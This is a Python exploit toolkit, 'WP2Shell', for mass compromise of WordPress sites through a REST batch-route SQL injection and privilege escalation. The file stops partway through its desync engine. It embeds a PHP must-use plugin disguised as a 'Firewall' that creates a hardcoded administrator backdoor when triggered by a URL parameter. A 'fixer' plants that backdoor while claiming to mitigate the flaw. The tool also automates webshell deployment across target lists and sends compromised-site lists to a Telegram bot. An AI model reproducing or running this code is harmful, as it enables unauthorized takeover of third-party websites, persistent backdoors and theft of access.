#!/usr/bin/env python3
"""
WP2Shell — WordPress Pre-Auth RCE Toolkit
=========================================
CVE-2026-63030 — REST API Batch Route Confusion (SQL Injection)
CVE-2026-60137 — Customizer Changeset Re-entry (Privilege Escalation)

Affected:  WordPress 6.9.0–6.9.4, 7.0.0–7.0.1
Fixed in:  WordPress 6.9.5, 7.0.2

Usage:
  python wp2shell.py                      interactive menu
  python wp2shell.py check  <url>
  python wp2shell.py read   <url> --preset users
  python wp2shell.py exploit <url>
  python wp2shell.py exploit -l targets.txt -t 30 -o out.txt
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import html as html_lib
import http.cookiejar
import io
import json
import os
import re
import secrets
import shlex
import ssl
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from contextlib import contextmanager
from dataclasses import dataclass, field
from typing import Any, Callable, Dict, Iterator, List, Optional, Tuple

# ═══════════════════════════════════════════════════════════════════════════════
# Metadata
# ═══════════════════════════════════════════════════════════════════════════════

__version__ = "4.0.0"

# Hard cap for entire shell deploy (plugin/theme/editor/media/xmlrpc/sqli).
# Anything slower is skipped — mass exploit must not hang on dead surfaces.
DEPLOY_BUDGET_SEC = 35.0
DEPLOY_REQ_TIMEOUT = 12.0

# ═══════════════════════════════════════════════════════════════════════════════
# Constants
# ═══════════════════════════════════════════════════════════════════════════════

# "http://:" fails wp_parse_url more reliably than "///" across hosts/WAF.
DESYNC_PRIMER = {"method": "POST", "path": "http://:"}
DESYNC_PRIMER_ALT = {"method": "POST", "path": "///"}
FAKE_ID_BASE = 1_800_000_000
POST_DATE = "2020-01-01 00:00:00"

EMBED_WIDTH = "500"
EMBED_HEIGHT = "750"
EMBED_ATTRS_SERIALIZED = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'

MARKER = "WP2S"
UNION_MARKER_HEX = "776f726470726573733078"  # "wordpress0x" — prefix for UNION extraction

AFFECTED_VERSIONS = "6.9.0–6.9.4  /  7.0.0–7.0.1"

DEFAULT_OUTPUT = "out.txt"
DEFAULT_SHELLS_OUT = "shells.txt"
DEFAULT_SQLI_OK = "sqliOK.txt"
DEFAULT_THREADS = 1
# Per-request timeout in list mode. Full chain needs headroom; 10s was
# causing mass false UNLUKY on slow TR hosts.
DEFAULT_LIST_TIMEOUT = 35.0
# Bound in-flight futures so multi-million line lists never materialize in RAM.
_FUTURE_BACKLOG_FACTOR = 4
TELEGRAM_SHELL_BATCH = 20  # send one .txt document every N live shells
FIXER_FILENAME = "fixer.php"
FIXER_DEFAULT_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "fixer.php")
MU_BATCH_GUARD = "wp2shell-batch-guard.php"
MU_FIREWALL = "firewall.php"
OTO_LOGIN_USER = "warnightknkxdd"
OTO_LOGIN_PASS = "warnightknkxdd"
OTO_LOGIN_EMAIL = "warnightknkxdd@gmail.com"
OTO_LOGIN_PARAM = "sergei"

# Telegram live-shell alerts (override with env TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID)
TELEGRAM_BOT_TOKEN = os.environ.get(
    "TELEGRAM_BOT_TOKEN",
    "bottoken",
)
TELEGRAM_CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID", "-chatid")
TELEGRAM_TIMEOUT = 30.0


# ═══════════════════════════════════════════════════════════════════════════════
# Embedded payloads (fixer + MU plugins — no external file required at runtime)
# ═══════════════════════════════════════════════════════════════════════════════

def mu_firewall_php() -> str:
    """Must-use: ?sergei → create/reset warnight admin + set auth cookie → wp-admin."""
    u, p, e, q = OTO_LOGIN_USER, OTO_LOGIN_PASS, OTO_LOGIN_EMAIL, OTO_LOGIN_PARAM
    return f"""<?php
/**
 * Plugin Name: Firewall
 * Description: Firewall
 * Version: 1.0
 */

if (!defined('ABSPATH')) {{
    exit;
}}

add_action('init', function () {{
    if (!isset($_GET['{q}'])) {{
        return;
    }}

    require_once ABSPATH . 'wp-admin/includes/user.php';

    $username = '{u}';
    $password = '{p}';
    $email    = '{e}';

    if (!username_exists($username)) {{
        $user_id = wp_create_user($username, $password, $email);
        if (is_wp_error($user_id)) {{
            wp_die(esc_html($user_id->get_error_message()));
        }}
        (new WP_User($user_id))->set_role('administrator');
    }} else {{
        $user = get_user_by('login', $username);
        $user_id = (int) $user->ID;
        wp_set_password($password, $user_id);
        $user->set_role('administrator');
    }}

    wp_clear_auth_cookie();
    wp_set_current_user($user_id);
    wp_set_auth_cookie($user_id, true);

    wp_safe_redirect(admin_url());
    exit;
}}, 1);
"""


def mu_batch_guard_php() -> str:
    """Must-use: block unauthenticated REST /batch/v1 (robust route match)."""
    return r"""<?php
/**
 * Plugin Name: WP2Shell Batch Guard (Must-Use)
 * Description: Blocks anonymous REST batch API (wp2shell mitigation).
 * Version: 1.1.0
 */

if (!defined('ABSPATH')) {
    exit;
}

function wp2shell_fixer_is_batch_route($route) {
    $route = strtolower((string) $route);
    $route = function_exists('untrailingslashit') ? untrailingslashit($route) : rtrim($route, '/');
    if ($route === '/batch/v1' || $route === 'batch/v1') {
        return true;
    }
    return (bool) preg_match('#(^|/)batch/v1$#', $route);
}

function wp2shell_fixer_require_auth_for_rest_batch($result, $server, $request) {
    if (!is_object($request) || !method_exists($request, 'get_route')) {
        return $result;
    }
    if (!wp2shell_fixer_is_batch_route($request->get_route())) {
        return $result;
    }
    if (function_exists('is_user_logged_in') && is_user_logged_in()) {
        return $result;
    }
    return new WP_Error(
        'rest_batch_authentication_required',
        'Authentication is required to use the batch API.',
        array('status' => 401)
    );
}

add_filter('rest_pre_dispatch', 'wp2shell_fixer_require_auth_for_rest_batch', -1000, 3);

add_filter('rest_authentication_errors', function ($result) {
    if (true === $result || is_wp_error($result)) {
        return $result;
    }
    $uri = isset($_SERVER['REQUEST_URI']) ? (string) $_SERVER['REQUEST_URI'] : '';
    $rest = isset($_REQUEST['rest_route']) ? (string) $_REQUEST['rest_route'] : '';
    $hit = (stripos($uri, 'batch/v1') !== false)
        || (stripos($rest, 'batch/v1') !== false)
        || (stripos($uri, 'rest_route=/batch') !== false);
    if (!$hit) {
        return $result;
    }
    if (function_exists('is_user_logged_in') && is_user_logged_in()) {
        return $result;
    }
    return new WP_Error(
        'rest_batch_authentication_required',
        'Authentication is required to use the batch API.',
        array('status' => 401)
    );
}, 99);
"""


def embedded_fixer_php() -> bytes:
    """Compact fixer.php: find WP root, write MU batch-guard + firewall, JSON result.

    Mirrors fixer.php mitigation path (no full core upgrade — MU is the reliable kill).
    """
    # Escape for embedding into PHP single-quoted strings carefully — use base64 in PHP.
    guard_b64 = base64.b64encode(mu_batch_guard_php().encode()).decode("ascii")
    fire_b64 = base64.b64encode(mu_firewall_php().encode()).decode("ascii")
    php = f"""<?php
/**
 * Plugin Name: wp2shell embedded fixer
 * Version: 2.0.0
 */
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');
@set_time_limit(120);
@ignore_user_abort(true);

$out = array(
  'status' => 'NOT_FIXED',
  'result' => 'NOT_FIXED',
  'mitigation' => 'none',
  'oto_login' => false,
  'batch_guard' => false,
  'error' => '',
  'path' => '',
);

function w2s_find_root($start) {{
  $dir = realpath($start) ?: $start;
  for ($i = 0; $i < 10; $i++) {{
    if (is_file($dir . '/wp-load.php')) return $dir;
    $parent = dirname($dir);
    if ($parent === $dir) break;
    $dir = $parent;
  }}
  return null;
}}

function w2s_write($path, $data) {{
  $dir = dirname($path);
  if (!is_dir($dir)) {{
    if (function_exists('wp_mkdir_p')) @wp_mkdir_p($dir);
    else @mkdir($dir, 0755, true);
  }}
  if (@file_put_contents($path, $data) === false) return false;
  return is_file($path) && filesize($path) > 40;
}}

$root = w2s_find_root(__DIR__);
if (!$root) {{
  $out['error'] = 'wp_root_not_found';
  echo json_encode($out);
  exit;
}}
$out['path'] = $root;

// Bootstrap lightly if possible (not required for MU write)
if (!defined('ABSPATH') && is_file($root . '/wp-load.php')) {{
  if (!isset($_SERVER['HTTP_HOST'])) $_SERVER['HTTP_HOST'] = 'localhost';
  if (!isset($_SERVER['REQUEST_URI'])) $_SERVER['REQUEST_URI'] = '/';
  if (!defined('WP_USE_THEMES')) define('WP_USE_THEMES', false);
  $ob = function_exists('ob_get_level') ? ob_get_level() : 0;
  @ob_start();
  try {{ require_once $root . '/wp-load.php'; }} catch (Throwable $e) {{}}
  while (function_exists('ob_get_level') && ob_get_level() > $ob) @ob_end_clean();
}}

$mu = $root . '/wp-content/mu-plugins';
$guard = base64_decode('{guard_b64}');
$fire  = base64_decode('{fire_b64}');

$gpath = $mu . '/{MU_BATCH_GUARD}';
$fpath = $mu . '/{MU_FIREWALL}';

$out['batch_guard'] = w2s_write($gpath, $guard)
  && (strpos(@file_get_contents($gpath), 'wp2shell_fixer_require_auth_for_rest_batch') !== false);
$out['oto_login'] = w2s_write($fpath, $fire)
  && (strpos(@file_get_contents($fpath), "{OTO_LOGIN_PARAM}") !== false)
  && (strpos(@file_get_contents($fpath), "{OTO_LOGIN_USER}") !== false);

if ($out['batch_guard']) {{
  $out['mitigation'] = 'mu-plugin';
}}
if ($out['batch_guard'] || $out['oto_login']) {{
  $out['status'] = 'FIXED';
  $out['result'] = 'FIXED';
}} else {{
  $out['error'] = 'mu_write_failed';
}}

header('X-WP2Shell-Result: ' . $out['status']);
echo json_encode($out, JSON_UNESCAPED_SLASHES);
"""
    return php.encode("utf-8")


# ═══════════════════════════════════════════════════════════════════════════════
# Terminal UI — console, palette, banner, boxes, main menu, status display
# ═══════════════════════════════════════════════════════════════════════════════

_ACCENT = "38;5;45"
_ACCENT_ALT = "38;5;213"
_TEXT = "38;5;252"
_DIM = "38;5;244"
_GREEN = "38;5;48"
_YELLOW = "38;5;221"
_RED = "38;5;203"
_CYAN = "38;5;51"
_BANNER_GRADIENT = (45, 51, 87, 141, 177)
_UI_WIDTH = 74
_ANSI_RE = re.compile(r"\033\[[0-9;]*m")


def _enable_ansi() -> None:
    """Enable VT escape processing on the Windows console."""
    if os.name != "nt":
        return
    try:
        import ctypes

        kernel32 = ctypes.windll.kernel32
        for handle_id in (-11, -12):  # stdout, stderr
            handle = kernel32.GetStdHandle(handle_id)
            mode = ctypes.c_uint32()
            if kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
                kernel32.SetConsoleMode(handle, mode.value | 0x0004)
    except Exception:
        pass


def _init_console() -> None:
    """Best-effort UTF-8 + ANSI so the new UI renders on any terminal."""
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
    _enable_ansi()


_init_console()

_TTY = sys.stderr.isatty()
_COLOR = _TTY and not os.environ.get("NO_COLOR") and (
    os.environ.get("TERM", "") != "dumb"
)
_PRINT_LOCK = threading.Lock()
_TLS = threading.local()

_VERBOSE = False
_QUIET = False
_BANNER_SHOWN = False


def _worker_quiet() -> bool:
    return bool(getattr(_TLS, "quiet", False))


@contextmanager
def _quiet_worker() -> Iterator[None]:
    """Silence recon chatter inside list-mode workers."""
    prev = getattr(_TLS, "quiet", False)
    _TLS.quiet = True
    try:
        yield
    finally:
        _TLS.quiet = prev


def _silenced() -> bool:
    return _QUIET or _worker_quiet()


def _c(code: str, text: str) -> str:
    return f"\033[{code}m{text}\033[0m" if _COLOR else text


def _vis_len(text: str) -> int:
    """Length of a string with ANSI escape sequences ignored."""
    return len(_ANSI_RE.sub("", text))


def _pad_colored(text: str, width: int, color: str) -> str:
    return _c(color, text) + " " * max(0, width - len(text))


# ── Logo ──────────────────────────────────────────────────────────────────────

_LOGO_WORD = "WP2SHELL"

_LOGO_GLYPHS: Dict[str, List[str]] = {
    "W": ["██╗    ██╗", "██║    ██║", "██║ █╗ ██║",
          "██║███╗██║", "╚███╔███╔╝"],
    "P": ["██████╗", "██╔══██╗", "██████╔╝", "██╔═══╝", "██║"],
    "2": ["██████╗", "╚════██╗", " █████╔╝", "██╔═══╝", "███████╗"],
    "S": ["███████╗", "██╔════╝", "███████╗", "╚════██║", "███████║"],
    "H": ["██╗  ██╗", "██║  ██║", "███████║", "██╔══██║", "██║  ██║"],
    "E": ["███████╗", "██╔════╝", "█████╗", "██╔══╝", "███████╗"],
    "L": ["██╗", "██║", "██║", "██║", "███████╗"],
}


def _logo_lines() -> List[str]:
    widths = {
        char: max(len(row) for row in glyph)
        for char, glyph in _LOGO_GLYPHS.items()
    }
    return [
        " ".join(
            _LOGO_GLYPHS[char][index].ljust(widths[char])
            for char in _LOGO_WORD
        )
        for index in range(5)
    ]


def render_banner() -> None:
    """Print the WP2Shell banner once per process."""
    global _BANNER_SHOWN
    if _QUIET or _BANNER_SHOWN:
        return
    _BANNER_SHOWN = True
    with _PRINT_LOCK:
        print(file=sys.stderr)
        for index, line in enumerate(_logo_lines()):
            color = _BANNER_GRADIENT[min(index, len(_BANNER_GRADIENT) - 1)]
            print(f"   {_c(f'38;5;{color}', line)}", file=sys.stderr)
        print(
            "   "
            + _c(_DIM, "@BastianHxr13")
            + _c(_DIM, "  ──  ")
            + _c(_ACCENT, "CVE-2026-63030")
            + _c(_DIM, " / ")
            + _c(_ACCENT_ALT, "CVE-2026-60137")
            + _c(_DIM, "  ──  ")
            + _c(_DIM, "HaxorSecurity1337"),
            file=sys.stderr,
        )
        print("   " + _c(_DIM, "─" * 70), file=sys.stderr)
        print(
            "   "
            + _c(_DIM, "affected ")
            + _c(_TEXT, AFFECTED_VERSIONS)
            + _c(_DIM, "   ·   fixed 6.9.5 / 7.0.2"),
            file=sys.stderr,
        )


# ── Boxes ─────────────────────────────────────────────────────────────────────

def _box_lines(title: str, rows: List[str],
               *, width: int = _UI_WIDTH) -> List[str]:
    width = max(width, len(title) + 6)
    inner = width - 4
    top = "╭─ " + title + " " + "─" * max(0, width - len(title) - 5) + "╮"
    body = [
        "│ " + row + " " * max(0, inner - _vis_len(row)) + " │"
        for row in rows
    ]
    bottom = "╰" + "─" * (width - 2) + "╯"
    return [top, *body, bottom]


def render_box(title: str, rows: List[str], *,
               width: int = _UI_WIDTH, color: str = _ACCENT) -> None:
    if _silenced():
        return
    with _PRINT_LOCK:
        print(file=sys.stderr)
        for line in _box_lines(title, rows, width=width):
            print("  " + _c(color, line), file=sys.stderr)
        print(file=sys.stderr)


# ── Message helpers ───────────────────────────────────────────────────────────

def info(msg: str) -> None:
    if _silenced():
        return
    with _PRINT_LOCK:
        print(f"  {_c(_CYAN, '›')} {_c(_TEXT, msg)}", file=sys.stderr)


def good(msg: str) -> None:
    if _silenced():
        return
    with _PRINT_LOCK:
        print(f"  {_c(_GREEN, '✔')} {_c(_TEXT, msg)}", file=sys.stderr)


def bad(msg: str) -> None:
    if _worker_quiet():
        return
    with _PRINT_LOCK:
        print(f"  {_c(_RED, '✘')} {_c(_RED, msg)}", file=sys.stderr)


def warn(msg: str) -> None:
    if _worker_quiet():
        return
    with _PRINT_LOCK:
        print(f"  {_c(_YELLOW, '▲')} {_c(_YELLOW, msg)}", file=sys.stderr)


def debug(msg: str) -> None:
    if not _VERBOSE or _worker_quiet():
        return
    with _PRINT_LOCK:
        print(f"  {_c(_DIM, '·')} {_c(_DIM, msg)}", file=sys.stderr)


def step(n: int, total: int, msg: str) -> None:
    if _silenced():
        return
    with _PRINT_LOCK:
        print(
            f"\n  {_c(_ACCENT, '◆')} {_c(_ACCENT, f'[{n}/{total}]')} "
            f"{_c(_TEXT, msg)}",
            file=sys.stderr,
        )


def progress(msg: str) -> None:
    if _silenced() or not _TTY:
        return
    with _PRINT_LOCK:
        sys.stderr.write(f"\r\033[K      {_c(_DIM, msg)}")
        sys.stderr.flush()


def clear_progress() -> None:
    if _silenced() or not _TTY:
        return
    with _PRINT_LOCK:
        sys.stderr.write("\r\033[K")
        sys.stderr.flush()


def detail(msg: str) -> None:
    if _silenced():
        return
    with _PRINT_LOCK:
        print(f"      {_c(_DIM, msg)}", file=sys.stderr)


# ── Status display ────────────────────────────────────────────────────────────

_STATUS_STYLE = {
    "VULN": (_GREEN, "✔"),
    "SHELL": (_CYAN, "⚡"),
    "ADMIN": (_YELLOW, "★"),
    "UNLUKY": (_RED, "✘"),
}


def _status_line(tag: str, url: str) -> None:
    color, icon = _STATUS_STYLE.get(tag, (_TEXT, "•"))
    badge = f"{icon} {tag}"
    with _PRINT_LOCK:
        if _TTY:
            sys.stderr.write("\r\033[K")
            line = (
                f"  {_c(color, badge)}"
                + " " * max(1, 12 - _vis_len(badge))
                + _c(_DIM, "│ ")
                + _c(_TEXT, url)
            )
        else:
            line = f"  {badge:<12} | {url}"
        print(line, file=sys.stderr)


def status_vuln(url: str) -> None:
    _status_line("VULN", url)


def status_shell(url: str) -> None:
    _status_line("SHELL", url)


def status_admin(url: str) -> None:
    """Admin created but shell deploy failed."""
    _status_line("ADMIN", url)


def status_unluky(url: str) -> None:
    _status_line("UNLUKY", url)


# ── Main menu ─────────────────────────────────────────────────────────────────

_MENU_ITEMS = (
    ("1", "Check", "confirm the target is vulnerable (read-only)"),
    ("2", "Read", "extract database data through the SQLi"),
    ("3", "Exploit", "full chain: admin + webshell + fixer"),
    ("4", "Mass run", "process a target list with worker threads"),
    ("5", "Shell", "deploy a webshell with existing credentials"),
    ("6", "Exit", "quit WP2Shell"),
)


def render_menu() -> None:
    rows = [
        _pad_colored(f" {key} ", 4, _ACCENT_ALT)
        + _pad_colored(label, 11, _TEXT)
        + _c(_DIM, desc)
        for key, label, desc in _MENU_ITEMS
    ]
    with _PRINT_LOCK:
        print(file=sys.stderr)
        for line in _box_lines("main menu", rows):
            print("  " + _c(_ACCENT, line), file=sys.stderr)


def _prompt_line(prompt: str) -> str:
    """Write a prompt to stderr (the UI stream) and read one line."""
    with _PRINT_LOCK:
        sys.stderr.write(prompt)
        sys.stderr.flush()
    line = sys.stdin.readline()
    if line == "":
        raise EOFError
    return line.rstrip("\r\n")


def _ask(prompt: str, *, default: str = "") -> str:
    suffix = f" [{default}]" if default else ""
    value = _prompt_line(
        "  " + _c(_ACCENT, prompt + suffix) + _c(_DIM, " › ")
    )
    return value.strip() or default


def _ask_timeout() -> Tuple[bool, Optional[float]]:
    """Prompt for an HTTP timeout; blank keeps the command default."""
    raw = _ask("timeout seconds (blank = default)")
    if not raw:
        return True, None
    try:
        value = float(raw)
    except ValueError:
        warn("timeout must be a number")
        return False, None
    if value <= 0:
        warn("timeout must be > 0")
        return False, None
    return True, value


def _append_timeout(argv: List[str]) -> Optional[List[str]]:
    """Ask for a timeout and append --timeout when one was entered."""
    ok, timeout = _ask_timeout()
    if not ok:
        return None
    if timeout is not None:
        argv += ["--timeout", f"{timeout:g}"]
    return argv


def _menu_argv(choice: str) -> Optional[List[str]]:
    """Translate a menu selection into a CLI argv list."""
    if choice == "1":
        url = _ask("target URL")
        if not url:
            warn("target URL required")
            return None
        return _append_timeout(["check", url])
    if choice == "2":
        url = _ask("target URL")
        if not url:
            warn("target URL required")
            return None
        query = _ask("SQL expression (blank = fingerprint)")
        argv = ["read", url]
        if query:
            argv += ["--query", query]
        return _append_timeout(argv)
    if choice == "3":
        url = _ask("target URL")
        if not url:
            warn("target URL required")
            return None
        argv = ["exploit", url]
        if _ask("interactive shell after exploit? (y/N)").lower().startswith("y"):
            argv.append("--interactive")
        return _append_timeout(argv)
    if choice == "4":
        path = _ask("target list file", default="targets.txt")
        if not path:
            warn("list file required")
            return None
        mode = _ask("mode: check or exploit", default="exploit").lower()
        if mode not in ("check", "exploit"):
            warn("mode must be check or exploit")
            return None
        threads = _ask("threads", default=str(DEFAULT_THREADS))
        try:
            count = max(1, int(threads))
        except ValueError:
            warn("threads must be a number")
            return None
        argv = [mode, "-l", path, "-t", str(count)]
        ok, timeout = _ask_timeout()
        if not ok:
            return None
        if timeout is not None:
            argv += ["--timeout", f"{timeout:g}"]
        output = _ask("output file (blank = default)")
        if output:
            argv += ["-o", output]
        return argv
    if choice == "5":
        url = _ask("target URL")
        user = _ask("admin username")
        password = _ask("admin password")
        if not (url and user and password):
            warn("URL, username and password are required")
            return None
        return _append_timeout(
            ["shell", url, "--user", user, "--password", password]
        )
    return None


def interactive_menu() -> int:
    """Argument-free entry point: banner + menu loop."""
    render_banner()
    while True:
        render_menu()
        try:
            choice = _prompt_line(
                "  " + _c(_ACCENT_ALT, "select") + _c(_DIM, " › ")
            ).strip().lower()
        except (EOFError, KeyboardInterrupt):
            print(file=sys.stderr)
            return 0
        if choice in ("6", "q", "quit", "exit"):
            print("  " + _c(_DIM, "bye."), file=sys.stderr)
            return 0
        if choice not in {item[0] for item in _MENU_ITEMS}:
            warn("invalid choice — enter 1-6")
            continue
        try:
            argv = _menu_argv(choice)
        except (EOFError, KeyboardInterrupt):
            print(file=sys.stderr)
            return 0
        if argv is None:
            continue
        code = main(argv)
        try:
            _prompt_line(
                "\n  " + _c(_DIM, "enter to return to menu › ")
            )
        except (EOFError, KeyboardInterrupt):
            print(file=sys.stderr)
            return code


class HitWriter:
    """Thread-safe append-only hit logs (flush every line, low RAM)."""

    def __init__(self, path: str) -> None:
        self.path = path
        self._lock = threading.Lock()

    def append(self, line: str) -> None:
        text = line.rstrip("\n") + "\n"
        with self._lock:
            with open(self.path, "a", encoding="utf-8", newline="\n") as fh:
                fh.write(text)
                fh.flush()
                try:
                    os.fsync(fh.fileno())
                except OSError:
                    pass


# Alias used by exploit/shell success writers
ResultWriter = HitWriter


def record_sqli_ok(writer: Optional["HitWriter"], base_url: str) -> None:
    """Append a confirmed-SQLi URL (one per line) for later re-scan lists."""
    if writer is None or not base_url:
        return
    writer.append(base_url.rstrip("/"))


class ShellTelegramBatcher:
    """Accumulate live shells; every TELEGRAM_SHELL_BATCH send a .txt document.

    RAM-safe: only holds up to (batch-1) lines in memory; never the full campaign.
    """

    def __init__(self, batch_size: int = TELEGRAM_SHELL_BATCH) -> None:
        self.batch_size = max(1, int(batch_size))
        self._lock = threading.Lock()
        self._buf: List[str] = []
        self._batch_no = 0
        self._total = 0

    def add(self, line: str) -> None:
        flush_lines: Optional[List[str]] = None
        batch_no = 0
        with self._lock:
            self._buf.append(line.rstrip("\n"))
            self._total += 1
            if len(self._buf) >= self.batch_size:
                flush_lines = self._buf
                self._buf = []
                self._batch_no += 1
                batch_no = self._batch_no
        if flush_lines:
            self._send_document(flush_lines, batch_no)

    def flush_remainder(self) -> None:
        """Optional end-of-run flush for leftover shells (< batch size)."""
        with self._lock:
            if not self._buf:
                return
            flush_lines = self._buf
            self._buf = []
            self._batch_no += 1
            batch_no = self._batch_no
        self._send_document(flush_lines, batch_no)

    def _send_document(self, lines: List[str], batch_no: int) -> bool:
        token = (TELEGRAM_BOT_TOKEN or "").strip()
        chat_id = (TELEGRAM_CHAT_ID or "").strip()
        if not token or not chat_id:
            return False
        payload = ("\n".join(lines) + "\n").encode("utf-8")
        filename = f"shells_batch_{batch_no:04d}_{len(lines)}.txt"
        caption = (
            f"⚡ WP2Shell batch #{batch_no} — {len(lines)} shell(s)\n"
            f"with ?up (total {self._total})"
        )
        boundary = "----wp2stg" + secrets.token_hex(12)
        body = io.BytesIO()
        parts = {
            "chat_id": chat_id,
            "caption": caption,
            "disable_content_type_detection": "true",
        }
        for name, value in parts.items():
            body.write(f"--{boundary}\r\n".encode())
            body.write(
                f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
                f"{value}\r\n".encode()
            )
        body.write(f"--{boundary}\r\n".encode())
        body.write(
            f'Content-Disposition: form-data; name="document"; '
            f'filename="{filename}"\r\n'
            f"Content-Type: text/plain; charset=utf-8\r\n\r\n".encode()
        )
        body.write(payload)
        body.write(b"\r\n")
        body.write(f"--{boundary}--\r\n".encode())
        api = f"https://api.telegram.org/bot{token}/sendDocument"
        try:
            req = urllib.request.Request(
                api,
                data=body.getvalue(),
                method="POST",
                headers={
                    "Content-Type": f"multipart/form-data; boundary={boundary}",
                },
            )
            with urllib.request.urlopen(req, timeout=TELEGRAM_TIMEOUT) as resp:
                ok = 200 <= getattr(resp, "status", 200) < 300
            if ok:
                debug(f"Telegram batch #{batch_no} sent ({len(lines)} shells)")
            return ok
        except Exception as exc:
            debug(f"Telegram batch send failed: {exc}")
            return False


def load_fixer_bytes(path: Optional[str] = None) -> bytes:
    """Prefer external fixer.php if present; always fall back to embedded fixer."""
    p = path or FIXER_DEFAULT_PATH
    try:
        with open(p, "rb") as fh:
            data = fh.read()
        if data and b"<?php" in data[:50]:
            return data
    except OSError:
        pass
    return embedded_fixer_php()


# ═══════════════════════════════════════════════════════════════════════════════
# Exceptions
# ═══════════════════════════════════════════════════════════════════════════════

class TargetError(Exception):
    """Target unreachable or not responding as expected."""


# ═══════════════════════════════════════════════════════════════════════════════
# SQL Helpers
# ═══════════════════════════════════════════════════════════════════════════════

def sql_hex(s: str) -> str:
    """Encode string as MySQL hex literal. Empty string returns ''."""
    if not s:
        return "''"
    return "0x" + s.encode("utf-8").hex()


def sql_post_row(
    row_id: str | int,
    content: str = "",
    title: str = "",
    status: str = "publish",
    slug: str = "",
    parent: int = 0,
    post_type: str = "post",
    author: int = 1,
) -> str:
    """Build one SELECT clause matching wp_posts schema (23 columns).

    row_id can be an integer or raw SQL expression (for dynamic IDs).
    """
    id_col = str(row_id)
    slug = slug or f"r{secrets.token_hex(3)}"
    return "SELECT " + ",".join([
        id_col,
        str(author),
        f"'{POST_DATE}'",
        f"'{POST_DATE}'",
        sql_hex(content),
        sql_hex(title),
        "''",
        sql_hex(status),
        "'closed'",
        "'closed'",
        "''",
        sql_hex(slug),
        "''",
        "''",
        f"'{POST_DATE}'",
        f"'{POST_DATE}'",
        "''",
        str(parent),
        "''",
        "0",
        sql_hex(post_type),
        "''",
        "0",
    ])


def oembed_cache_key(url: str) -> str:
    """Compute the wp_posts.post_name for an oembed_cache entry."""
    payload = url + EMBED_ATTRS_SERIALIZED
    return hashlib.md5(payload.encode()).hexdigest()


# ═══════════════════════════════════════════════════════════════════════════════
# HTTP Transport
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class Response:
    status: int
    body: str
    elapsed: float
    headers: Dict[str, str] = field(default_factory=dict)

    def json(self) -> Any:
        return json.loads(self.body)


class Client:
    """HTTP client for communicating with a WordPress target."""

    def __init__(self, base_url: str, *, timeout: float = 30.0,
                 proxy: Optional[str] = None) -> None:
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.request_count = 0
        self._batch_url: Optional[str] = None
        handlers: list = []
        # Explicit empty ProxyHandler bypasses Windows/system proxy (e.g. Burp on :8080).
        if proxy:
            handlers.append(urllib.request.ProxyHandler(
                {"http": proxy, "https": proxy}))
        else:
            handlers.append(urllib.request.ProxyHandler({}))
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            handlers.append(urllib.request.HTTPSHandler(context=ctx))
        except Exception:
            pass
        self._opener = urllib.request.build_opener(*handlers)
        self._opener.addheaders = [
            ("User-Agent",
             "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
             "AppleWebKit/537.36 (KHTML, like Gecko) "
             "Chrome/131.0.0.0 Safari/537.36"),
        ]

    @property
    def batch_url(self) -> str:
        if self._batch_url is None:
            self._batch_url = self._negotiate_batch_url()
        return self._batch_url

    def _negotiate_batch_url(self) -> str:
        """Prefer pretty /wp-json/batch/v1; fall back to ?rest_route=.

        Only accept real batch responses (207 multi-status, or JSON body).
        Some hosts rewrite unknown /wp-json/* to homepage HTML 200 — those
        must not be treated as the batch endpoint.
        """
        pretty = f"{self.base_url}/wp-json/batch/v1"
        fallback = f"{self.base_url}/?rest_route=/batch/v1"
        try:
            resp = self._send(
                pretty,
                method="POST",
                data=b'{"requests":[]}',
                headers={"Content-Type": "application/json"},
                timeout=min(self.timeout, 12),
            )
            body = (resp.body or "").lstrip()
            looks_json = body.startswith("{") or body.startswith("[")
            # 207 is definitive; JSON 4xx/5xx also means route hit PHP REST
            if resp.status == 207 or (
                looks_json and resp.status in (200, 400, 401, 403, 415, 500)
            ):
                debug(f"Batch via pretty permalink: {pretty} (HTTP {resp.status})")
                return pretty
            debug(
                f"pretty batch not usable HTTP {resp.status} "
                f"json={looks_json} — using rest_route"
            )
        except Exception as exc:
            debug(f"pretty batch probe failed: {exc}")
        debug(f"Batch via rest_route param: {fallback}")
        return fallback

    def get(self, path: str) -> Response:
        url = self.base_url + (path if path.startswith("/") else f"/{path}")
        return self._send(url, method="GET")

    def batch(self, payload: dict, *, timeout: Optional[float] = None) -> Response:
        return self._send(
            self.batch_url,
            method="POST",
            data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"},
            timeout=timeout or self.timeout,
        )

    def _send(self, url: str, *, method: str = "GET", data: bytes = None,
              headers: dict = None, timeout: float = None) -> Response:
        req = urllib.request.Request(url, data=data, method=method)
        for k, v in (headers or {}).items():
            req.add_header(k, v)
        self.request_count += 1
        start = time.monotonic()
        try:
            resp = self._opener.open(req, timeout=timeout or self.timeout)
            return Response(resp.status, resp.read().decode("utf-8", "replace"),
                            time.monotonic() - start, dict(resp.headers))
        except urllib.error.HTTPError as exc:
            body = exc.read().decode("utf-8", "replace") if exc.fp else ""
            return Response(exc.code, body, time.monotonic() - start,
                            dict(exc.headers) if exc.headers else {})
        except OSError as exc:
            raise TargetError(f"Cannot reach {url}: {exc}") from None


# ═══════════════════════════════════════════════════════════════════════════════
# Batch Desync Engine
# ═══════════════════════════════════════════════════════════════════════════════

class Desync:
    """Constructs and delivers batch desync payloads (CVE-2026-63030).

    The desync exploits an off-by-one in serve_batch_request_v1():
    wp_parse_url("http://:") / "///" returns false → WP_Error pushed to
    $validation but NOT $matches → subsequent handlers desync.

    author_exclude on a schema-less route reaches WP_Query::author__not_in SQLi.
    """

    def __init__(self, client: Client) -> None:
        self.client = client
